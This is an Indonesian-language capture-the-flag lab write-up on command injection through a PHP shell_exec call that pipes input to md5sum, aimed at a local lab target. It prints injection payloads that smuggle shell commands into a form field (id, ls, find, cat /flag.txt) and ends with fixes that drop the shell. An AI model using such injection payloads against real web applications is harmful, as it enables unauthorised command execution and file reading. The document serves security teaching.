# Writeup — Lab 01: Command Injection via `echo`

**Tingkat:** Mudah · **Target:** `http://127.0.0.1:8001` · **Modul:** Web Exploitation (Sesi 9)

---

## 1. Kenali backend dari bentuk output

Masukkan input biasa, misal `hello`. Hasilnya:

```
5d41402abc4b2a76b9719d911017c592  -
```

Perhatikan **dua spasi lalu tanda minus** di akhir. Itu format keluaran perintah
shell `md5sum`, bukan fungsi `md5()` PHP. Kesimpulan: aplikasi memanggil shell.

Kode yang kira-kira dipakai:

```php
$result = shell_exec("echo " . $_POST['inputText'] . " | md5sum");
```

`$_POST['inputText']` masuk ke string shell **tanpa escape**. Inilah bug-nya.

---

## 2. Keluar dari `echo`

Petunjuk "beyond echo" berarti: kita tidak perlu mengubah `echo`, cukup
menyisipkan perintah **setelah** `echo` selesai.

```bash
hello; id #
```

Shell memecahnya menjadi:
1. `echo hello` — jalan normal
2. `id` — perintah kita
3. `#` — mengomentari sisa baris, sehingga `| md5sum` tidak ikut dijalankan

Hasil:

```
hellouid=33(www-data) gid=33(www-data) groups=33(www-data)
```

RCE terkonfirmasi.

---

## 3. Enumerasi

```bash
x; pwd; ls -la #
```

Hasil: direktori kerja `/var/www/html`, isinya hanya `index.php` — flag tidak
di webroot.

```bash
x; find / -iname "*flag*" -not -path "/proc/*" 2>/dev/null #
```

`2>/dev/null` penting: tanpa itu respons banjir "Permission denied" dan nama
file flag tenggelam. Hasil: `/flag.txt`.

---

## 4. Ambil flag

```bash
x; cat /flag.txt #
```

```
b067c374-81f7-4b1f-b05b-7d884260355d
```

---

## 5. Kenapa berhasil, dan cara memperbaikinya

| Aspek | Penjelasan |
| :--- | :--- |
| Akar masalah | Input user masuk ke `shell_exec()` tanpa escape |
| Yang bukan masalah | `echo`-nya sendiri. `echo` cuma perantara |
| Perbaikan minimal | `escapeshellarg($_POST['inputText'])` |
| Perbaikan terbaik | Tidak pakai shell: `hash('md5', $input)` |

Perbaikan terbaik ada di [`../labs/01-command-injection/patched/index.php`](../labs/01-command-injection/patched/index.php).
Terapkan payload yang sama ke versi patched — hasilnya hanya hash biasa, tidak
ada eksekusi perintah, karena tidak ada shell yang terlibat.

---

## Pelajaran untuk lomba

1. **Bentuk output membocorkan implementasi.** `  -` di akhir = `md5sum`.
2. **`#` adalah senjata utama.** Tanpa itu, sisa perintah setelah payload akan
   error dan menutupi hasil.
3. **`2>/dev/null` wajib** saat enumerasi lewat command injection.
4. Perbaikan bukan "saring karakter `;`" — itu blocklist dan mudah dilewati.
   Perbaikan benar adalah **tidak memakai shell sama sekali**.
